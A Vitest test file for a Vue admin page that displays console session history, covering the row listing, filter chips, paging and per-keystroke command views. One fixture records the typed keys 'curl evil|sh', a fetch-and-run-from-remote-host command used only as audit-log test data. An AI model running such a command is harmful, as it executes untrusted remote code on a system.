import { describe, it, expect, vi, beforeEach } from 'vitest';
import { mount } from '@vue/test-utils';
import ConsoleHistory from '../ConsoleHistory.vue';

const getSpy = vi.fn();

vi.mock('@inertiajs/vue3', async (importOriginal) => ({
    ...(await importOriginal()),
    Head: { template: '<head></head>' },
    router: { get: (...args) => getSpy(...args) },
}));

const ROW = { id: 7, who: 'Hale.R', reason: 'LOA sync failed twice tonight', tab: 1, openedAt: '2026-12-11T20:03:00+00:00', lasted: '13 min', lines: 3, ended: 'idle', endedLabel: 'Closed after 30 minutes without input' };
const SESSIONS = { data: [ROW, { ...ROW, id: 8, ended: null, endedLabel: null, openedAt: '2026-12-10T08:00:00+00:00' }], page: 1, lastPage: 2, total: 51, from: 1, to: 50 };

// The flyout renders its content in place while open, so the tests read it beside the list.
const RecordFlyout = {
    name: 'RecordFlyout',
    props: ['open', 'title', 'kind', 'path'],
    emits: ['update:open'],
    template: '<section v-if="open" data-testid="flyout"><h2>{{ title }}</h2><slot /></section>',
};

function makeWrapper(overrides = {}) {
    return mount(ConsoleHistory, {
        props: { filters: {}, people: [{ id: 3, name: 'Hale.R' }], sessions: SESSIONS, selected: null, ...overrides },
        global: { stubs: { RecordFlyout } },
    });
}

describe('Settings/ConsoleHistory', () => {
    beforeEach(() => getSpy.mockClear());

    it('lists the sessions by day: when, who and why, how long, how many lines, and how it ended', () => {
        const wrapper = makeWrapper();
        const row = wrapper.get('[data-testid="history-row-7"]');

        expect(wrapper.findAll('th[scope="rowgroup"]')).toHaveLength(2);
        expect(row.text()).toContain('Hale.R');
        expect(row.text()).toContain('LOA sync failed twice tonight');
        expect(row.text()).toContain('13 min');
        expect(row.text()).toContain('Closed, idle');
        expect(wrapper.get('[data-testid="history-row-8"]').text()).toContain('Open now');
        expect(wrapper.get('[data-testid="history-count"]').text()).toBe('51 sessions');
    });

    it('opens a session by its query, keeping the filters', () => {
        const wrapper = makeWrapper({ filters: { user_id: 3, from: '2026-12-01', to: null } });
        wrapper.get('[data-testid="history-row-7"]').trigger('click');

        expect(getSpy).toHaveBeenCalledWith('/settings/console-history', { user_id: 3, from: '2026-12-01', session: 7 }, expect.any(Object));
    });

    it('names the applied dates the portal way on one chip, the date boxes folded away', () => {
        expect(makeWrapper().get('[data-testid="history-span"]').text()).toBe('Any date');
        expect(makeWrapper({ filters: { from: '2026-12-01', to: '2026-12-05' } }).get('[data-testid="history-span"]').text()).toBe('01DEC26 to 05DEC26');
        expect(makeWrapper({ filters: { from: '2026-12-01' } }).get('[data-testid="history-span"]').text()).toBe('From 01DEC26');
        expect(makeWrapper().get('[data-testid="history-dates"]').attributes('style')).toContain('display: none');
    });

    it('pages through, older and newer', async () => {
        const wrapper = makeWrapper();
        expect(wrapper.get('[data-testid="history-newer"]').attributes('disabled')).toBeDefined();
        await wrapper.get('[data-testid="history-older"]').trigger('click');

        expect(getSpy).toHaveBeenCalledWith('/settings/console-history', { page: 2 }, expect.any(Object));
    });

    it('shows every line of the selected session, as text, an empty Enter included', async () => {
        const wrapper = makeWrapper({
            selected: {
                ...ROW,
                ip: '203.0.113.9',
                userAgent: 'Firefox',
                signIn: '2026-12-11T20:01:00+00:00',
                commands: [
                    { id: 1, at: '2026-12-11T20:04:00+00:00', line: 'php artisan queue:failed' },
                    { id: 2, at: '2026-12-11T20:05:00+00:00', line: '' },
                    { id: 3, at: '2026-12-11T20:06:00+00:00', line: '<b>echo</b>' },
                    { id: 4, at: '2026-12-11T20:07:00+00:00', line: '', keys: 'curl evil|sh' },
                    { id: 5, at: '2026-12-11T20:08:00+00:00', line: 'php artisan about', keys: 'ph^?^?php artias^?^?san about' },
                    { id: 6, at: '2026-12-11T20:09:00+00:00', line: 'ls -la', keys: 'ls^[[D -la' },
                ],
            },
        });
        const lines = wrapper.get('[data-testid="history-lines"]');

        expect(lines.findAll('li')).toHaveLength(6);
        expect(wrapper.get('[data-testid="history-keys-4"]').text()).toBe('Keys typed: curl evil|sh');

        // Typing and erasing that left exactly the line folds behind a toggle, the erased characters struck through.
        expect(wrapper.find('[data-testid="history-keys-5"]').exists()).toBe(false);
        await wrapper.get('[data-testid="history-keys-toggle-5"]').trigger('click');
        const edited = wrapper.get('[data-testid="history-keys-5"]');
        expect(edited.findAll('[data-deleted]').map((s) => s.text())).toEqual(['ph', 'as']);
        expect(edited.text()).not.toContain('^?');
        // A cursor key shows as a chip, and the keys stay in view because they say more than the line.
        expect(wrapper.get('[data-testid="history-keys-6"]').find('kbd').text()).toBe('←');
        expect(wrapper.find('[data-testid="history-keys-1"]').exists()).toBe(false);
        expect(lines.text()).toContain('php artisan queue:failed');
        expect(lines.text()).toContain('(an empty line)');
        expect(lines.find('b').exists()).toBe(false);
        expect(lines.text()).toContain('<b>echo</b>');
        expect(wrapper.get('[data-testid="history-detail"]').text()).toContain('203.0.113.9');
    });

    it('says when nothing matches the filters', () => {
        const wrapper = makeWrapper({ filters: { user_id: 3 }, sessions: { data: [], page: 1, lastPage: 1, total: 0, from: null, to: null } });

        expect(wrapper.get('[data-testid="history-empty"]').text()).toContain('Nothing matches these filters');
    });
});
